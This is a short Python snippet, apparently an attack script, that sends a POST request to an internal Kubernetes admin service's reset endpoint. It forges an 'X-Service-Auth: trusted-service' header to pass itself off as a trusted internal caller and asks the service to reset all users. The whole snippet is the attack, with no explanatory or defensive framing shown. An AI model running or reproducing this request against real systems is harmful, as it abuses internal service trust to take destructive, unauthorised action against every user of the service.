
headers = {
    "X-Service-Auth": "trusted-service",
    "Content-Type": "application/json"
}

data = {"action": "resetAllUsers"}

response = requests.post("http://admin-service.default.svc.cluster.local/admin/reset", headers=headers, json=data)

print(response.status_code)
print(response.text)
